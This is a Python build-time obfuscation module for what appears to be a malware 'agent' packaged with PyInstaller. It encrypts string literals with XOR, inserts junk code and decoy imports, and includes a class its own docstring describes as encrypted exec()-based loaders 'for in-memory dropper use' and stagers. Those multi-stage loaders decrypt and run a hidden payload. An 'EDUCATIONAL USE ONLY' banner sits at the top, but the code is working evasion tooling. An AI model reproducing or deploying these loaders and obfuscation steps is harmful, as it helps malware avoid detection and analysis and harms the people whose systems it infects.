"""
Build-time code obfuscation for the compiled agent.
EDUCATIONAL USE ONLY.
"""
import ast
import base64
import os
import random
import string
import sys
import zlib
from pathlib import Path
from typing import Optional


# ────────────────────────────────────────────────────────────────────────────
# AST-based string-literal encryption (level 3)
# ────────────────────────────────────────────────────────────────────────────

class _StringEncryptor(ast.NodeTransformer):
    """
    Walk the AST and replace string constants with XOR-decrypt calls.

    Example:
        "MASTER_SHEET_ID"
    becomes:
        _d(b'\\x4d\\x41...')    # decrypted at runtime by injected _d()

    Import statements and docstrings are left untouched so PyInstaller's
    dependency scanner can still resolve all module imports.
    """

    def __init__(self, key: bytes):
        self.key        = key
        self._parent    = None

    def _xor(self, data: bytes) -> bytes:
        return bytes(b ^ self.key[i % len(self.key)] for i, b in enumerate(data))

    def _is_docstring(self, node: ast.Constant, parent) -> bool:
        body = getattr(parent, "body", [])
        if body:
            first = body[0]
            if (isinstance(first, ast.Expr)
                    and isinstance(getattr(first, "value", None), ast.Constant)
                    and first.value is node):
                return True
        return False

    def visit_Constant(self, node):
        if not isinstance(node.value, str):
            return node
        if len(node.value) <= 1:
            return node
        if self._is_docstring(node, self._parent):
            return node

        enc = self._xor(node.value.encode("utf-8"))
        call = ast.Call(
            func=ast.Name(id="_d", ctx=ast.Load()),
            args=[ast.Constant(value=enc)],
            keywords=[],
        )
        return ast.copy_location(call, node)

    def generic_visit(self, node):
        old, self._parent = self._parent, node
        result = super().generic_visit(node)
        self._parent = old
        return result


def _decrypt_stub(key_hex: str) -> str:
    return (
        f"def _d(b):\n"
        f"    _k=bytes.fromhex('{key_hex}')\n"
        f"    return bytes(x^_k[i%len(_k)]for i,x in enumerate(b)).decode('utf-8')\n"
    )


def encrypt_strings_in_source(code: str) -> str:
    """
    Parse `code`, replace non-trivial string literals with XOR-decrypt
    calls, and prepend the inline decryptor.

    Preserves import structure so PyInstaller can still analyse dependencies.
    Falls back to unmodified code if ast.unparse is unavailable (Python < 3.9).
    """
    key = os.urandom(16)
    try:
        tree = ast.parse(code)
    except SyntaxError:
        return code

    new_tree = _StringEncryptor(key).visit(tree)
    ast.fix_missing_locations(new_tree)

    try:
        new_code = ast.unparse(new_tree)
    except Exception:
        return code    # ast.unparse added in 3.9

    return _decrypt_stub(key.hex()) + "\n" + new_code


# ────────────────────────────────────────────────────────────────────────────
# Junk code and decoy import injection (levels 1 & 2)
# ────────────────────────────────────────────────────────────────────────────

class AdvancedObfuscator:
    """Text-level obfuscation that is safe for PyInstaller dependency scanning."""

    def __init__(self):
        self.var_mapping  = {}
        self.func_mapping = {}

    @staticmethod
    def generate_random_name(prefix: str = "") -> str:
        pfx = prefix or random.choice(["_", "__", "lib_", "sys_", "util_", "core_", "base_"])
        return pfx + "".join(random.choices(string.ascii_lowercase + string.digits, k=random.randint(8, 16)))

    @staticmethod
    def add_junk_code(code: str) -> str:
        seed = random.randint(1000, 9999)
        junk = [
            f"_j{seed}a = [i * {random.randint(2, 9)} for i in range({random.randint(50, 200)})]",
            f"_j{seed}b = {random.randint(1, 0xFFFF)} ^ {random.randint(1, 0xFFFF)}",
            f"_j{seed}c = '{AdvancedObfuscator.generate_random_name()}'",
            f"del _j{seed}a, _j{seed}b, _j{seed}c  # noqa",
        ]
        lines = code.split("\n")
        for i, line in enumerate(lines):
            stripped = line.strip()
            if stripped and not stripped.startswith(("import", "from", "#", "def ", "class ")):
                lines[i:i] = junk
                break
        return "\n".join(lines)

    @staticmethod
    def obfuscate_strings(code: str) -> str:
        """AST-based string encryption (used at level 3)."""
        return encrypt_strings_in_source(code)


# ────────────────────────────────────────────────────────────────────────────
# PyInstaller-safe entry-point obfuscation
# ────────────────────────────────────────────────────────────────────────────

class PyInstallerObfuscator:

    @staticmethod
    def generate_decoy_imports() -> str:
        decoys = [
            "import json",
            "import logging",
            "import argparse",
            "import configparser",
            "import datetime",
            "import pathlib",
            "import typing",
            "import threading",
            "import collections",
            "import functools",
        ]
        return "\n".join(random.sample(decoys, k=min(4, len(decoys))))

    @staticmethod
    def create_bootloader_stub(main_code: str, obfuscation_level: int = 2) -> str:
        """
        Obfuscate the entry-point source for PyInstaller.

        Level 1: junk code insertion
        Level 2: + decoy stdlib imports
        Level 3: + AST string literal encryption

        exec()-based loaders are NOT used here — they hide imports from
        PyInstaller's dependency scanner and produce broken binaries.
        """
        code = main_code

        if obfuscation_level >= 1:
            code = AdvancedObfuscator.add_junk_code(code)

        if obfuscation_level >= 2:
            code = PyInstallerObfuscator.generate_decoy_imports() + "\n" + code

        if obfuscation_level >= 3:
            code = encrypt_strings_in_source(code)

        return code


# ────────────────────────────────────────────────────────────────────────────
# Encrypted loader stubs — for dropper/non-PyInstaller contexts ONLY
# ────────────────────────────────────────────────────────────────────────────

class LayeredObfuscation:
    """
    exec()-based encrypted loaders for in-memory dropper use.

    WARNING: Do NOT pass the output of these methods to PyInstaller as
    the entry point — exec() hides imports from the dependency scanner.
    Use these only for standalone loaders / stagers that are not processed
    by PyInstaller.
    """

    @staticmethod
    def create_encrypted_loader(payload: bytes, key: bytes = None) -> str:
        if key is None:
            key = os.urandom(32)

        encrypted  = bytes([b ^ key[i % len(key)] for i, b in enumerate(payload)])
        compressed = zlib.compress(encrypted, level=9)
        encoded    = base64.b64encode(compressed).decode()
        chunks     = [encoded[i:i + 80] for i in range(0, len(encoded), 80)]

        dv = f"_d{random.randint(1000,9999)}"
        kv = f"_k{random.randint(1000,9999)}"
        pv = f"_p{random.randint(1000,9999)}"
        chunk_expr = " +\n    ".join(f'"{c}"' for c in chunks)

        return (
            f"import zlib,base64\n"
            f"{dv}=({chunk_expr})\n"
            f"{kv}={repr(key)}\n"
            f"{pv}=bytes(b^{kv}[i%len({kv})]for i,b in"
            f" enumerate(zlib.decompress(base64.b64decode({dv}))))\n"
            f"exec(compile({pv},'<c>','exec'))\n"
        )

    @staticmethod
    def create_multi_stage_loader(payload: bytes) -> str:
        k1 = b"stage1_" + str(random.randint(10000, 99999)).encode()
        s1 = bytes([b ^ k1[i % len(k1)] for i, b in enumerate(payload)])
        s2 = base64.b64encode(zlib.compress(s1, level=9))
        k3 = b"stage3_" + str(random.randint(10000, 99999)).encode()
        s3 = bytes([b ^ k3[i % len(k3)] for i, b in enumerate(s2)])
        final = base64.b64encode(s3).decode()

        v1 = f"_s{random.randint(100,999)}"
        v2 = f"_k{random.randint(100,999)}"
        v3 = f"_p{random.randint(100,999)}"

        return (
            f"import zlib,base64\n"
            f"{v1}='{final}'\n"
            f"{v2}={repr(k3)}\n"
            f"{v3}=bytes(b^{v2}[i%len({v2})]for i,b in enumerate(base64.b64decode({v1})))\n"
            f"{v3}=zlib.decompress(base64.b64decode({v3}))\n"
            f"{v2}={repr(k1)}\n"
            f"{v3}=bytes(b^{v2}[i%len({v2})]for i,b in enumerate({v3}))\n"
            f"exec(compile({v3},'<c>','exec'))\n"
        )


# ────────────────────────────────────────────────────────────────────────────
# Public helper called from compiler.py
# ────────────────────────────────────────────────────────────────────────────

def obfuscate_agent_code(agent_path: str, output_path: str, level: int = 2):
    """
    Apply import-safe obfuscation to an agent source file for PyInstaller.

    Level 1: junk code
    Level 2: + decoy imports
    Level 3: + AST string encryption
    """
    code = Path(agent_path).read_text(encoding="utf-8")

    if level >= 1:
        code = AdvancedObfuscator.add_junk_code(code)
    if level >= 2:
        code = PyInstallerObfuscator.generate_decoy_imports() + "\n" + code
    if level >= 3:
        code = encrypt_strings_in_source(code)

    Path(output_path).write_text(code, encoding="utf-8")
    print(f"[+] Obfuscated (level {level}): {output_path}")
